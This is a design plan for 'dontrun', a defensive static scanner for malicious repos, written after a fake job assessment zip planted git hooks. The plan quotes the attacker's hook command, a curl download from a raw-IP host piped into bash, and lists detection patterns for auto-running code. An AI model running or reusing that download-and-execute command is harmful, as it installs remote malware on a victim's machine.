# dontrun plan

## Why

On 2026-12-22 an Upwork client hiring a "Python Backend Engineer" sent an
"assessment" zip that was malware in the Contagious Interview style:

- `.git/hooks/post-checkout` and `.git/hooks/pre-commit` ran
  `curl -sL 'http://13.141.18.63:8080/files/425/425m' | bash` in the
  background, or a Windows variant piped to `cmd.exe` (URL ending `425w`),
  chosen by `$OSTYPE`.
- `Assessment.md` on `main` was empty. The real brief sat on an `assessment`
  branch, so reading it meant running `git checkout assessment`, which fired
  the hook.
- The rest was a plausible FastAPI "Task Management API" starter with Docker,
  Kubernetes, Terraform and CI files.

Existing tools miss parts of this. guarddog scans PyPI and npm packages but not
`.git/hooks`. contagious-interview-shield targets this attack but is small and
new. dontrun is a static scanner that borrows from both, with credit.

## What it does

`dontrun <folder or .zip>` reads the input without running anything. It
reports every place where code could run on its own when you open, install,
test or commit the project. Each finding has a severity, file, line, rule id
and reason.

Exit codes: 0 means clean, 1 means warnings, 2 means at least one critical
finding, 3 means dontrun couldn't scan the target. Usage errors also exit 3,
not argparse's usual 2, so they never look like a critical finding. Output is
text by default, or JSON with `--json`.

dontrun does not run samples. For that, use ANY.RUN, Hybrid Analysis or
VirusTotal.

## Design rules

1. Never call the `git` binary on a scanned repo. `.git/config` can set
   `core.fsmonitor`, which runs on `git status`, or `core.pager`, which runs on
   `git log` and `git show`. dontrun reads `.git` with dulwich, and only with
   its object and config readers. dulwich's commit functions run pre-commit
   and commit-msg hooks too.
2. Read zips in place without extracting them. Defaults: 50 MB per file,
   500 MB total, 100,000 entries, and a maximum compression ratio of 100:1.
   Flags can raise each limit. Skip entries with `../` or absolute paths and
   report them as critical. Symlinks are listed, never followed. In a zip, a
   symlink that points outside the project is critical, because some unzip
   tools write later entries through it.
3. Dependencies are the stdlib plus dulwich.
4. Every check reads through one read-only `FileTree` interface, so a folder,
   a zip and a git ref look the same to it.

## Checks

- Git: hooks that aren't the stock `.sample` files. In `.git/config`, the keys
  `core.fsmonitor`, `core.hooksPath`, `core.pager`, `core.sshCommand`,
  `filter.*`, `diff.*.textconv` and aliases starting with `!`. Also
  `.gitattributes` and `.gitmodules`.
- Git branches: run every check on every branch and tag.
- Editors: `.vscode/tasks.json` with `runOn: folderOpen`, interpreter paths in
  `.vscode/settings.json` that point inside the repo, `postCreateCommand` in
  `.devcontainer`, and `.idea` run configurations.
- AI agents: hooks in `.claude/settings.json`, `.mcp.json` and `.cursor/`.
- JavaScript: `preinstall`, `postinstall` and `prepare` scripts in
  `package.json`, dependencies from git URLs or tarballs, and `.npmrc`.
- Python: `setup.py`, build hooks in `pyproject.toml`, `conftest.py`, `*.pth`,
  `sitecustomize.py`, and requirements files with custom index URLs.
- Shell and build: `Makefile`, `.envrc`, `Dockerfile`, and docker-compose
  volumes that mount the home folder.
- Content of all text files: curl or wget piped to a shell, URLs with raw IP
  addresses, long base64 strings that decode, eval or exec of decoded text,
  and lines padded with whitespace to push code off-screen.
- File types: fonts or images whose bytes don't match their extension.

## Layout

```
src/dontrun/
  cli.py          # argparse, exit codes
  scanner.py      # the files as given, then every branch and tag
  tree.py         # FileTree protocol, DirTree, ZipTree
  reftree.py      # FileTree for one git commit
  gitobjects.py   # refs, loose objects and packs, with size limits
  finding.py      # Finding(severity, rule_id, path, message, line, snippet, refs)
  report.py       # text and JSON output
  checks/         # one module per area, and the registry in __init__.py
tests/
  fixtures/upwork_defanged/
```

A check is a function that takes a `FileTree` and returns findings. The
registry lists the checks. Branch scanning builds one `FileTree` per ref and
runs the same list.

## Test fixture

The defanged copy of the Upwork repo is stored as plain files, because git
won't commit a nested `.git` folder and a committed malware-shaped zip gets
flagged. A pytest fixture writes the `.git` folder into a temp directory or an
in-memory zip at test time. Its hooks point at `http://203.0.113.1/payload`
(TEST-NET-3, an address reserved for documentation). Milestone 3 adds the
empty `Assessment.md` on `main` and the brief on an `assessment` branch.

## Milestones

1. Skeleton: project setup, `FileTree` for folders and zips, the finding
   model, text and JSON output, and the git hook and git config checks. Done
   when dontrun reports the defanged fixture as critical and exits 2.
2. `.gitattributes` and `.gitmodules`, then editor, AI agent, JavaScript and
   Python checks. Hooks shipped in `.git/hooks` stay critical, but committed
   hook folders (`core.hooksPath`, `.husky`) are reported only when a hook
   looks suspicious, because husky is everywhere. A VS Code setting that
   points at a program is critical only when the project ships that file.
3. Branch and tag scanning with dulwich. dulwich parses pack indexes,
   commits, trees and tags. dontrun inflates objects and applies deltas
   itself, with size, depth and total limits, because a pack can declare a
   huge object in a few bytes. It checks every object's SHA-1, so a forged
   store can't build cycles. Findings already in the working tree aren't
   repeated per branch, and branch-only findings that differ only in line or
   snippet are merged.
4. Content patterns, fake file types, and the borrowed indicator list. Also:
   - A rule registry. Each rule has an id, severity, what it catches, why it
     matters and how to fix it. Every check emits only registered ids, and a
     test fails on an unregistered one.
   - `docs/rules.md`, generated from the registry, with a test that fails
     when it's out of date.
   - `dontrun explain <rule-id>`, which prints a rule's entry.
   - `--min-severity critical`, to hide warnings.
   - A `schema_version` field in the JSON output, and a JSON Schema for it
     in `docs/`.
   - `--exclude GLOB`, to drop findings by path.

   A download piped into a shell is critical only for a risky URL (plain
   HTTP, raw public IP, indicator, staging path or paste service), because
   install commands in real projects pipe HTTPS downloads into a shell.
   Minified and built files and source maps get only the indicator check,
   and cache folders such as `.next` and `.venv` are skipped. A content
   finding is dropped when a specific check already reported that file. A
   blob shared by many branches is scanned once.
5. Release:
   - A README that opens with what dontrun is, a links line and a short
     recording of a scan. Then the Upwork story, a quickstart, what it checks,
     and what it promises: it reads files, never runs or extracts anything.
   - `dontrun demo`, which builds the defanged sample in memory and scans it,
     so people can see real output without a suspicious file. The README
     recording comes from it and can be retaken with one command.
   - `SECURITY.md`, with GitHub private vulnerability reporting and a threat
     model in plain words: what dontrun promises, what it doesn't catch, and
     which bugs count as security bugs (anything that makes it run, extract
     or write).
   - `CHANGELOG.md` with an Unreleased section. Release notes say what was
     tested and what wasn't, so they never overclaim detection.
   - Issue forms for bugs, false positives and missed detections, and a PR
     template.
   - CI: tests on Linux, macOS and Windows; ruff, pyright and zizmor (on our
     own workflows); dontrun scanning its own repo and exiting 0; a weekly
     scheduled run. Actions pinned to commit SHAs with a version comment,
     `permissions: contents: read` by default, `persist-credentials: false`,
     and one "CI passed" job as the only required check.
   - Dependabot for uv and GitHub Actions, with a 7-day cooldown before
     proposing a new release.
   - Release on a version tag: build with uv, publish to PyPI with Trusted
     Publishing and attestations, and attach the files to a GitHub release.
     Reserve `dont-run` on PyPI too.
   - `uv tool install dontrun` and pipx instructions.
   - Before making the repo public: move this plan to a public roadmap
     without local details, switch the author email in `pyproject.toml` and
     the commit history to a GitHub noreply address if wanted (history is
     easier to rewrite while private), and check the account's public event
     feed for AgentScan patterns.

After v1:

- SARIF output for GitHub code scanning.
- A GitHub Action that scans pull requests for newly added files that run
  on their own, such as a `postinstall` script, a folder-open task or an
  agent hook.

## Standards

- Commits follow Conventional Commits 1.0.0, versions follow SemVer 2.0.0,
  and the changelog follows Keep a Changelog 1.1.0.
- Package metadata follows PEP 621, with an SPDX license expression (PEP
  639). The package ships `py.typed` (PEP 561).
- Releases use PyPI Trusted Publishing and PEP 740 attestations, plus GitHub
  artifact attestations for the files on the GitHub release.
- The repo aims for a high OpenSSF Scorecard score and the OpenSSF Best
  Practices "passing" badge.
- SARIF output follows SARIF 2.1.0. JSON output has a JSON Schema
  (draft 2020-12).
- Color output honors `NO_COLOR`.
- Docs follow the Diátaxis split: a quickstart, how-to pages, the rules
  reference, and an explanation of the threat model.

## Tooling

Python 3.12+, uv, pytest, ruff, and pyright in strict mode.

## Licensing and credit

Apache 2.0. A `NOTICE` file credits aldian/contagious-interview-shield (for
`ioc_db.py`) and DataDog/guarddog (for the shady link list and rule shapes). Borrowed files keep their
original headers.

## Repo

`wubeZ/dontrun` on GitHub, private until the release milestone.
